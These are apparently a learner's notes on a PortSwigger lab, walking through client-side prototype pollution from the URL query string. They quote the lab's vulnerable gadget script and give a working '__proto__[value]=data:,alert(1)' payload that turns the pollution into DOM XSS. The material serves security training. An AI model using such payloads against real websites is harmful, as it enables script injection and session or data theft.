---
title: "Client-Side Prototype Pollution via Browser APIs | PortSwigger"
description: >-
  Client-Side Prototype Pollution via Browser APIs notes for PortSwigger Web Security Academy labs, including exploitation workflow, payload testing, Burp Suite validation, and remediation context.
icon: code-branch
layout:
  width: default
  title:
    visible: true
  description:
    visible: false
  tableOfContents:
    visible: true
  outline:
    visible: true
  pagination:
    visible: false
  metadata:
    visible: true
  tags:
    visible: true
  actions:
    visible: true
---
# Client-Side Prototype Pollution via Browser APIs

### Client-Side Prototype Pollution Using Browser APIs

{% embed URL="https://portswigger.net/web-security/prototype-pollution/client-side/browser-apis/lab-prototype-pollution-client-side-prototype-pollution-via-browser-apis" %}

#### Lab Context

This lab is vulnerable to a **DOM XSS** triggered via a **client-side prototype pollution**. /
The developers have identified a potential gadget and tried to fix it, but it is possible to **circle the patch**.

Objective:

* Find a **source** to add arbitrary properties to `Object.prototype`
* Identify a **gadget property** leading to JavaScript execution
* Combine both to trigger `alert()`

### 1) Source: `Object.prototype` Pollution via the URL

#### Injection from the Query String

Pollution is tested via URL:

```javascript
/?__proto__[foo]=bar
```

#### Control in Console

In the browser console:

```javascript
console.log({}.foo)
```

Result: `bar`/
This confirms that one manages to inject a property into the global prototype.

<figure><img src="../../.gitbook/assets/image (123).png" alt=""><figcaption></figcaption></figure>

### 2) Understanding Impact: Changing the Behavior of Objects

Example prototype modification via an object:

```javascript
const jordan = {
}

jordan.__proto__.country = "Andorra"
```

<figure><img src="../../.gitbook/assets/image (124).png" alt=""><figcaption></figcaption></figure>

Then:

```bash
console.log({}.country)
```

All objects now inherit `country`, which shows the overall effect of pollution.

<figure><img src="../../.gitbook/assets/image (125).png" alt=""><figcaption></figcaption></figure>

### 3) Gadget: Dynamic Loading of a Script via Inherited Property

The interesting file is:

`/resources/js/searchLoggerConfigurable.js`

```javascript
async function logQuery(url, params) {
    try {
        await fetch(url, {method: "post", keepalive: true, body: JSON.stringify(params)});
    } catch(e) {
        console.error("Failed storing query");
    }
}

async function searchLogger() {
    let config = {params: deparam(new URL(location).searchParams.toString()), transport_url: false};
    Object.defineProperty(config, 'transport_url', {configurable: false, writable: false});
    if(config.transport_url) {
        let script = document.createElement('script');
        script.src = config.transport_url;
        document.body.appendChild(script);
    }
    if(config.params && config.params.search) {
        await logQuery('/logger', config.params);
    }
}

window.addEventListener("load", searchLogger);
```

#### Key Script Behaviour (summary)

* It builds an object `config` containing:
* `params` (from URL)
* `transport_url` initialized to `false`
* It locks `config.transport_url` with `Object.defineProperty(... configurable:false, writable:false)`
* Then:
* if `config.transport_url` is truthy → it creates a `<script>` and makes `script.src = config.transport_url`

#### Why Does It Work Despite the Patch?

Like `transport_url` ** is not really defined with a usable value**, the code can go **find a value inherited from the prototype** (poluted).

So if we inject the right property into `Object.prototype`, it is used as the source of the script.

### 4) Exploitation: Force `script.src` via Prototype

#### Step 1: Prove the Gadget

By injecting:

```bash
/?__proto__[value]=bar
```

The browser creates:

```javascript
<script src="bar"></script>
```

<figure><img src="../../.gitbook/assets/image (126).png" alt=""><figcaption></figcaption></figure>

`src` is controllable.

#### Step 2: Run JS via a `data:` URL

Payload final :

```javascript
/?__proto__[value]=data:,alert(1)
```

Observed result:

```javascript
<script src="data:,alert(1)"><div></div></script>
```

The browser interprets `data:,alert(1)` and executes `alert(1)`: **DOM XSS successfully**.

<figure><img src="../../.gitbook/assets/image (127).png" alt=""><figcaption></figcaption></figure>
